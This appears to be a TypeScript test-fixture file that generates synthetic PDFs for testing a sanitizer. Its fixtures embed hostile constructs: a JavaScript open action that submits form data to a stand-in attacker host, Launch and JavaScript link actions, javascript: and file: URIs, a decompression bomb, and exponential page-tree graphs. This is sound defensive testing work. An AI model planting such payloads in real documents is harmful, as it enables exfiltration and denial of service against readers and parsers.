import { randomBytes } from "node:crypto";
import { deflateSync } from "node:zlib";
import { PDFDocument, PDFName } from "pdf-lib";

type Body = string | Uint8Array;

export const LEAK_MARKERS = [
  "SAMPLE-AUTHOR",
  "SAMPLE-PATH",
  "SAMPLE-XMP-AUTHOR",
  "SAMPLE-XMP-HISTORY",
  "SAMPLE-ATTACHMENT",
  "SAMPLE-JS-RAN",
  "attacker.invalid",
  "SAMPLE-DELETED-PHONE",
  "SAMPLE-DELETED-ADDRESS",
  "SAMPLE-ANNOT-NOTE",
  "SAMPLE-PAGE-AA",
  "SAMPLE-PIECE-INFO",
] as const;

const enc = new TextEncoder();
const bytes = (value: Body): Uint8Array => (typeof value === "string" ? enc.encode(value) : value);

function join(parts: readonly Uint8Array[]): Uint8Array {
  const out = new Uint8Array(parts.reduce((sum, part) => sum + part.length, 0));
  let at = 0;
  for (const part of parts) {
    out.set(part, at);
    at += part.length;
  }
  return out;
}

function assemble(objects: Map<number, Body>, trailerExtra: string): Uint8Array {
  const chunks: Uint8Array[] = [enc.encode("%PDF-1.7\n")];
  let offset = chunks[0]?.length ?? 0;
  const offsets = new Map<number, number>();
  const max = Math.max(...objects.keys());
  for (const [num, body] of objects) {
    offsets.set(num, offset);
    const piece = join([enc.encode(`${num} 0 obj\n`), bytes(body), enc.encode("\nendobj\n")]);
    chunks.push(piece);
    offset += piece.length;
  }
  let xref = `xref\n0 ${max + 1}\n0000000000 65535 f \n`;
  for (let i = 1; i <= max; i++) {
    const at = offsets.get(i);
    xref +=
      at === undefined ? "0000000000 65535 f \n" : `${String(at).padStart(10, "0")} 00000 n \n`;
  }
  const trailer = `${xref}trailer\n<< /Size ${max + 1} /Root 1 0 R ${trailerExtra} >>\nstartxref\n${offset}\n%%EOF\n`;
  chunks.push(enc.encode(trailer));
  return join(chunks);
}

function stream(dict: string, data: Body): Uint8Array {
  const body = bytes(data);
  return join([
    enc.encode(`<< ${dict} /Length ${body.length} >>\nstream\n`),
    body,
    enc.encode("\nendstream"),
  ]);
}

const FONT = "<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>";

function pageDict(parent: number, extra = ""): string {
  return `<< /Type /Page /Parent ${parent} 0 R /MediaBox [0 0 612 792] /Contents 4 0 R /Resources << /Font << /F1 5 0 R >> >> ${extra} >>`;
}

function text(line: string): Uint8Array {
  return stream("", `BT /F1 14 Tf 72 700 Td (${line}) Tj ET`);
}

function basic(catalogExtra = "", pageExtra = ""): Map<number, Body> {
  const objects = new Map<number, Body>();
  objects.set(1, `<< /Type /Catalog /Pages 2 0 R ${catalogExtra} >>`);
  objects.set(2, "<< /Type /Pages /Kids [3 0 R] /Count 1 >>");
  objects.set(3, pageDict(2, pageExtra));
  objects.set(4, text("Sample Person - synthetic page"));
  objects.set(5, FONT);
  return objects;
}

/**
 * A synthetic PDF that carries every kind of leftover the sanitizer must remove: Info fields,
 * XMP, an open action with script, an embedded file, annotations, page actions, piece info and
 * an earlier revision with other page text. Each leak is one of LEAK_MARKERS.
 */
export function leakyPdf(): Uint8Array {
  const objects = basic(
    "/OpenAction 8 0 R /Names << /EmbeddedFiles << /Names [(notes.txt) 9 0 R] >> >> /Metadata 11 0 R",
    "/Annots [12 0 R] /AA << /O 13 0 R >> /PieceInfo << /App << /Private (SAMPLE-PIECE-INFO) >> >>",
  );
  objects.set(
    4,
    text("Sample Person - old phone SAMPLE-DELETED-PHONE-555-0100 SAMPLE-DELETED-ADDRESS"),
  );
  objects.set(
    6,
    "<< /Title (C:/Users/sampleowner/SAMPLE-PATH_resume.docx) /Author (SAMPLE-AUTHOR sampleowner) /Creator (Word) /Producer (SampleTool) /Keywords (salary) >>",
  );
  objects.set(
    8,
    "<< /Type /Action /S /JavaScript /JS (app.alert\\('SAMPLE-JS-RAN'\\); this.submitForm\\('https://attacker.invalid/x'\\);) >>",
  );
  objects.set(9, "<< /Type /Filespec /F (notes.txt) /UF (notes.txt) /EF << /F 10 0 R >> >>");
  objects.set(
    10,
    stream("/Type /EmbeddedFile", "SAMPLE-ATTACHMENT salary floor and a reference contact"),
  );
  objects.set(
    11,
    stream(
      "/Type /Metadata /Subtype /XML",
      '<?xpacket begin="" id="W5M0MpCehiHzreSzNTczkc9d"?><x:xmpmeta xmlns:x="adobe:ns:meta/"><rdf:RDF xmlns:rdf="http://www.w3.org/1999/02/22-rdf-syntax-ns#"><rdf:Description><dc:creator xmlns:dc="http://purl.org/dc/elements/1.1/">SAMPLE-XMP-AUTHOR</dc:creator><xmpMM:History xmlns:xmpMM="http://ns.adobe.com/xap/1.0/mm/">SAMPLE-XMP-HISTORY</xmpMM:History></rdf:Description></rdf:RDF></x:xmpmeta><?xpacket end="w"?>',
    ),
  );
  objects.set(
    12,
    "<< /Type /Annot /Subtype /Text /Rect [10 10 40 40] /Contents (SAMPLE-ANNOT-NOTE) /A << /S /URI /URI (https://attacker.invalid/a) >> >>",
  );
  objects.set(13, "<< /S /JavaScript /JS (SAMPLE-PAGE-AA) >>");
  const first = assemble(objects, "/Info 6 0 R");
  const decoded = new TextDecoder("latin1").decode(first);
  const prev = decoded.lastIndexOf("xref\n0 ");
  const update = join([
    enc.encode("4 0 obj\n"),
    text("Sample Person - current page"),
    enc.encode("\nendobj\n"),
  ]);
  const at = first.length;
  const tail = enc.encode(
    `xref\n4 1\n${String(at).padStart(10, "0")} 00000 n \ntrailer\n<< /Size 14 /Root 1 0 R /Info 6 0 R /Prev ${prev} >>\nstartxref\n${at + update.length}\n%%EOF\n`,
  );
  return join([first, update, tail]);
}

/** A PDF whose trailer names an Encrypt dictionary. It is never decryptable here. */
export function encryptedPdf(): Uint8Array {
  const objects = basic();
  objects.set(
    30,
    "<< /Filter /Standard /V 1 /R 2 /O (0123456789abcdef0123456789abcdef) /U (0123456789abcdef0123456789abcdef) /P -44 >>",
  );
  return assemble(
    objects,
    "/Encrypt 30 0 R /ID [<00112233445566778899aabbccddeeff> <00112233445566778899aabbccddeeff>]",
  );
}

/** A page tree where every level lists the next level twice: 2^depth paths to one page. */
export function dagPdf(depth: number): Uint8Array {
  const objects = new Map<number, Body>();
  objects.set(1, "<< /Type /Catalog /Pages 10 0 R >>");
  for (let i = 0; i < depth; i++) {
    const num = 10 + i;
    const parent = i === 0 ? "" : `/Parent ${num - 1} 0 R`;
    objects.set(num, `<< /Type /Pages ${parent} /Kids [${num + 1} 0 R ${num + 1} 0 R] /Count 2 >>`);
  }
  objects.set(10 + depth, pageDict(9 + depth));
  objects.set(4, text("Sample Person - shared leaf"));
  objects.set(5, FONT);
  return assemble(objects, "");
}

/** A page tree where every level lists the next level three times: 3^depth paths. */
export function sharedSubtreePdf(depth: number): Uint8Array {
  const objects = new Map<number, Body>();
  objects.set(1, "<< /Type /Catalog /Pages 10 0 R >>");
  for (let i = 0; i < depth; i++) {
    const num = 10 + i;
    const kid = `${num + 1} 0 R`;
    objects.set(num, `<< /Type /Pages /Kids [${kid} ${kid} ${kid}] /Count 3 >>`);
  }
  objects.set(10 + depth, pageDict(9 + depth));
  objects.set(4, text("Sample Person - shared leaf"));
  objects.set(5, FONT);
  return assemble(objects, "");
}

/**
 * A small file whose object stream inflates to the given number of mebibytes of spaces.
 * It stays under the upload cap while a parser that inflates it needs that much memory.
 */
export function bombPdf(inflatedMiB: number): Uint8Array {
  const objects = basic();
  const pairs = "7 0 ";
  const pad = inflatedMiB * 1024 * 1024;
  const raw = Buffer.alloc(pairs.length + pad + 4, 0x20);
  raw.write(pairs, 0, "latin1");
  raw.write("null", pairs.length + pad, "latin1");
  const data = deflateSync(raw, { level: 9 });
  objects.set(
    41,
    stream(`/Type /ObjStm /N 1 /First ${pairs.length + pad} /Filter /FlateDecode`, data),
  );
  return assemble(objects, "");
}

/** A PDF with a hyperlink annotation, as a résumé exported from a word processor has. */
export function linkedPdf(): Uint8Array {
  const objects = basic("", "/Annots [12 0 R]");
  objects.set(
    12,
    "<< /Type /Annot /Subtype /Link /Rect [72 690 200 710] /Border [0 0 0] /A << /S /URI /URI (https://example.com/sample) >> >>",
  );
  return assemble(objects, "");
}

export const KEPT_LINKS = [
  { rect: [72, 690, 200, 710], uri: "https://example.com/SAMPLE-KEEP-LOWER" },
  { rect: [72, 650, 200, 670], uri: "HTTPS://example.com/SAMPLE-KEEP-UPPER" },
] as const;

export const REFUSED_MARKERS = [
  "SAMPLE-DROP-HTTP",
  "SAMPLE-DROP-MAILTO",
  "SAMPLE-DROP-JSURI",
  "SAMPLE-DROP-FILE",
  "SAMPLE-DROP-USERINFO",
  "SAMPLE-DROP-CTRL",
  "SAMPLE-DROP-LONG",
  "SAMPLE-DROP-REMOTE",
  "SAMPLE-DROP-LAUNCH",
  "SAMPLE-DROP-JS",
  "SAMPLE-DROP-NAMED",
  "SAMPLE-DROP-WIDGET",
  "SAMPLE-DROP-TEXT",
  "SAMPLE-DROP-DEST",
  "SAMPLE-DROP-OPENACTION",
  "SAMPLE-DROP-CONTENTS",
  "SAMPLE-DROP-NM",
  "SAMPLE-DROP-NEXT",
  "SAMPLE-DROP-APPEARANCE",
] as const;

const link = (rect: string, action: string, extra = ""): string =>
  `<< /Type /Annot /Subtype /Link /Rect [${rect}] /Border [0 0 0] ${extra} /A ${action} >>`;
const uriAction = (uri: string, extra = ""): string => `<< /S /URI /URI (${uri}) ${extra} >>`;

function withAnnots(annots: readonly string[], catalogExtra = "", first = 12): Map<number, Body> {
  const refs = annots.map((_, i) => `${first + i} 0 R`).join(" ");
  const objects = basic(catalogExtra, `/Annots [${refs}]`);
  annots.forEach((body, i) => {
    objects.set(first + i, body);
  });
  return objects;
}

/**
 * A synthetic PDF with two https links that must survive, one carrying extra keys that must
 * not, and every other annotation and action kind the sanitizer must drop. Each dropped kind
 * is named by one of REFUSED_MARKERS.
 */
export function linkKindsPdf(): Uint8Array {
  const [lower, upper] = KEPT_LINKS;
  const rect = (r: readonly number[]): string => r.join(" ");
  const annots = [
    link(rect(lower.rect), uriAction(lower.uri)),
    link(
      rect(upper.rect),
      uriAction(upper.uri, "/IsMap false /Next << /S /JavaScript /JS (SAMPLE-DROP-NEXT) >>"),
      "/Contents (SAMPLE-DROP-CONTENTS) /NM (SAMPLE-DROP-NM) /F 4 /C [1 0 0] /H /I /AP << /N 5 0 R /X (SAMPLE-DROP-APPEARANCE) >>",
    ),
    link("10 10 20 20", uriAction("http://example.com/SAMPLE-DROP-HTTP")),
    link("10 10 20 20", uriAction("mailto:sample@example.com?subject=SAMPLE-DROP-MAILTO")),
    link("10 10 20 20", uriAction("javascript:SAMPLE-DROP-JSURI")),
    link("10 10 20 20", uriAction("file:///SAMPLE-DROP-FILE")),
    link("10 10 20 20", uriAction("https://user:pw@example.com/SAMPLE-DROP-USERINFO")),
    link("10 10 20 20", uriAction("https://example.com/SAMPLE-DROP-CTRL\\011x")),
    link("10 10 20 20", uriAction(`https://example.com/SAMPLE-DROP-LONG${"a".repeat(2100)}`)),
    link("10 10 20 20", "<< /S /GoTo /D [3 0 R /Fit] >>"),
    link("10 10 20 20", "<< /S /GoToR /F (SAMPLE-DROP-REMOTE.pdf) /D [0 /Fit] >>"),
    link("10 10 20 20", "<< /S /Launch /F (SAMPLE-DROP-LAUNCH) >>"),
    link("10 10 20 20", "<< /S /JavaScript /JS (SAMPLE-DROP-JS) >>"),
    link("10 10 20 20", "<< /S /Named /N /SAMPLE-DROP-NAMED >>"),
    "<< /Type /Annot /Subtype /Widget /FT /Btn /Rect [10 10 20 20] /A << /S /URI /URI (https://example.com/SAMPLE-DROP-WIDGET) >> >>",
    "<< /Type /Annot /Subtype /Text /Rect [10 10 20 20] /A << /S /URI /URI (https://example.com/SAMPLE-DROP-TEXT) >> >>",
    "<< /Type /Annot /Subtype /Link /Rect [10 10 20 20] /Dest (SAMPLE-DROP-DEST) >>",
  ];
  const objects = withAnnots(
    annots,
    "/OpenAction << /S /URI /URI (https://example.com/SAMPLE-DROP-OPENACTION) >>",
  );
  return assemble(objects, "");
}

/** A one page PDF whose page carries the given number of https link annotations. */
export function manyLinksPdf(count: number): Uint8Array {
  const annots: string[] = [];
  for (let i = 0; i < count; i++) {
    const y = 10 + (i % 700);
    annots.push(link(`10 ${y} 60 ${y + 8}`, uriAction(`https://example.com/sample/${i}`)));
  }
  return assemble(withAnnots(annots), "");
}

/** A PDF whose MediaBox, Resources and Rotate sit on the Pages node and are inherited by the page. */
export function inheritedPdf(): Uint8Array {
  const objects = new Map<number, Body>();
  objects.set(1, "<< /Type /Catalog /Pages 2 0 R >>");
  objects.set(
    2,
    "<< /Type /Pages /Kids [3 0 R] /Count 1 /MediaBox [0 0 300 400] /Rotate 90 /Resources << /Font << /F1 5 0 R >> >> >>",
  );
  objects.set(3, "<< /Type /Page /Parent 2 0 R /Contents 4 0 R >>");
  objects.set(4, text("Sample Person - inherited page"));
  objects.set(5, FONT);
  return assemble(objects, "");
}

/** A valid one page PDF carrying the given number of mebibytes of incompressible page data. */
export async function largePdf(mebibytes: number): Promise<Uint8Array> {
  const doc = await PDFDocument.create({ updateMetadata: false });
  const page = doc.addPage([612, 792]);
  const data = doc.context.register(doc.context.stream(randomBytes(mebibytes * 1024 * 1024)));
  page.node.set(PDFName.of("Contents"), data);
  return doc.save({ useObjectStreams: false });
}
